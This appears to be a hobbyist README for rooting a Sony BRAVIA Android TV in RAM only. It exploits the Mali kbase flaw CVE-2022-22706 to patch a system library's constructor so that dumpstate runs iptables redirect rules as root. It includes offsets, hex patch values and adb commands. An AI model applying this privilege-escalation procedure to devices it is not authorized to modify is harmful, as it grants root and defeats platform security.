# Sony BRAVIA ATV3: RAM-only root + local PTP redirect

Validated on **Sony BRAVIA 4K GB ATV3** (MT5891, Android TV 9, kernel 4.9.125,
Mali Midgard r28p0 / kbase UK 11.13). Everything lives in RAM only: a reboot
restores files, daemon state and iptables rules.

## Vulnerability: CVE-2022-22706 (Mali `kbase` page-cache write)

When importing a user buffer, `kbase` decides whether to pin pages read-only or
read-write based on `KBASE_REG_GPU_WR`, while CPU writability is controlled by
`KBASE_REG_CPU_WR`. With `CPU_WR` set and `GPU_WR` clear, a `shell` user
(uid 2000) gets a writable mapping of pages the kernel pinned read-only. If the
"user buffer" is a `MAP_PRIVATE` remap of a readable file, those are the
**page-cache pages of the file** itself, giving an arbitrary write into the
page cache of any file the caller can open for reading.

`tools/pcwrite_r28.c` is a port of `pcwrite3.c` (emdzej/sony-bravia-mtk-root,
originally for XBR-65X850D/r20p0) to r28p0/UK 11.13; only the `VERSION_CHECK`
handshake changed to `{11, 13}`. `tools/mali_probe.c` only reads the version;
`tools/pinpage.c` keeps the patched pages pinned with `mmap` + `mlock` so memory
pressure (e.g. the bugreport itself) cannot evict the patch from the page
cache.

## Constructor hijack in `libdumpstateutil.so`

The target is `/system/lib/libdumpstateutil.so` (36816 bytes, mode 0644):

| Offset | Original | Patch |
| --- | --- | --- |
| `0x7cf8` (`.init_array[0]`) | `0x000026c5` | `0x00005b64` |
| `0x5b64` | 124/372 bytes of unused soft-float helpers | constructor stub |

The stub (`tools/dumpstub2.S`, prebuilt bytes in `tools/stub2.hex`) forks a
child that executes `/system/bin/sh -c '<iptables ...>'` as root in the
`u:r:dumpstate:s0` context. The script adds the two IPv4 REDIRECT rules and
(best-effort, depending on IPv6 NAT support) the matching `ip6tables` rules,
writes both `iptables -S` / `ip6tables -S` listings to `/data/local/tmp/.brr`
and the boot ID to `.brs`; the parent tail-calls the original constructor at
`0x26c5`.

> **BRAVIA ATV3 note:** the tested Android TV 9 kernel (4.9.125) is built with
> `# CONFIG_IP6_NF_NAT is not set`. On this device the `ip6tables -t nat`
> rules cannot be installed and the IPv6 attempt fails harmlessly; only the
> IPv4 REDIRECT rules take effect. The kernel does not offer an IPv6
> equivalent without a kernel/firmware change. `dumpstate` loads the library as root;
`bugreportz` triggers it.

## Manual procedure (once per boot)

Requirements: `adb` on the host, TV reachable over ADB, NDK/Clang for armv7.
The binaries are not checked in:

```sh
cd root/bravia/tools
CC=$ANDROID_NDK/toolchains/llvm/prebuilt/linux-x86_64/bin/armv7a-linux-androideabi30-clang
$CC -static -O2 mali_probe.c -o mali_probe
$CC -static -O2 pcwrite_r28.c -o pcwrite_r28
$CC -static -O2 pinpage.c -o pinpage
export TV=<tv-ip>:5555            # optional; otherwise adb uses its only device
adb ${TV:+-s "$TV"} push mali_probe pcwrite_r28 pinpage stub2.hex /data/local/tmp/
adb ${TV:+-s "$TV"} shell 'chmod 755 /data/local/tmp/{mali_probe,pcwrite_r28,pinpage}'
```

1. **Check the kbase version** (must report `major=11 minor=13`):
   ```sh
   adb shell /data/local/tmp/mali_probe
   ```
2. **Patch the stub and the init array:**
   ```sh
   HEX=$(cat stub2.hex)
   adb shell "/data/local/tmp/pcwrite_r28 /system/lib/libdumpstateutil.so 5b64 $HEX"
   adb shell "/data/local/tmp/pcwrite_r28 /system/lib/libdumpstateutil.so 7cf8 645b0000"
   adb shell "/data/local/tmp/pinpage /system/lib/libdumpstateutil.so 5b64 7cf8"
   ```
3. **Trigger the root payload** (`dumpstate` loads the patched library):
   ```sh
   adb shell 'bugreportz &'
   sleep 3
   adb shell 'cat /data/local/tmp/.brr; cat /data/local/tmp/.brs; cat /proc/sys/kernel/random/boot_id'
   ```
   `.brr` contains the iptables listings with both REDIRECT rules (IPv4, plus
   IPv6 where supported), `.brs` the boot ID. The local PTP redirect is now active; the Pi/gateway relay is no
   longer needed.
4. **Clean up without rebooting:** `tools/unroot.sh` restores `.init_array` and
   the original 372 bytes at `0x5b64` and stops `pinpage`. A reboot also clears
   everything.

Check the marker files any time (no root channel needed):

```sh
adb shell 'grep REDIRECT /data/local/tmp/.brr'
```

## Automatic on every boot: `auto-root/`

`auto-root/` is a small Android app (`local.bravia.root`) that applies the same
page-cache patch via JNI on `BOOT_COMPLETED` (and `MY_PACKAGE_REPLACED`), pins
the pages, and then starts `bugreportz` through a **local ADB client**
(127.0.0.1:5555). This requires an ADB key authorized on the TV.

**ADB key:** At runtime the app reads the private key from `assets/adbkey`.
This key is **not** shipped with the repository and is ignored by
`.gitignore`. To build the app, copy your own key authorized on the TV (the one
your host ADB client uses) to `root/bravia/auto-root/assets/adbkey`:

```sh
cp ~/.android/adbkey root/bravia/auto-root/assets/adbkey   # never commit!
```

The key is embedded into the APK; do not distribute that APK.

**Build** (inside the SDK container; the build needs `javac`, `d8`/`aapt2`,
`apksigner` and the NDK):

```sh
podman run --rm -v "$PWD/root/bravia/auto-root:/work:z" \
  -v /opt/android-ndk:/opt/android-ndk:ro -w /work \
  localhost:fotorahmen-sdk:35 bash build.sh
# build.sh prints the signed APK as base64 on stdout (and writes /work/bravia.jks)
```

Keep the signing keystore outside the repository (or pass `KEYSTORE=/path/bravia.jks`)
so upgrades via `adb install -r` work.

**Install and launch once** (clears the package's stopped state):

```sh
adb install -r bravia-root.apk
adb shell am start -n local.bravia.root/.MainActivity
```

The app shows the status; “Jetzt einrichten” forces a fresh attempt. After a
reboot it verifies `.brs` (boot ID) and `.brr` (rules).

## Limitations

- Root exists only as a one-shot root process in context `u:r:dumpstate:s0`
  (`fork` → `sh -c iptables`), not as a persistent root daemon.
- SELinux stays `Enforcing`; the rules are installed through the legitimate
  `dumpstate` context.
- No Magisk, no modules, no system modification; a reboot removes everything.
- Firmware-specific offsets (`libdumpstateutil.so` size 36816 bytes,
  `.init_array` at `0x7cf8`, cave at `0x5b64`, kbase UK 11.13); do not port to
  other builds.
- Credits: the `pcwrite3.c` approach comes from emdzej/sony-bravia-mtk-root
  (<https://github.com/emdzej/sony-bravia-mtk-root>); the `libdumpstateutil`
  offsets and stub layout target the BRAVIA ATV3 on Android 9.
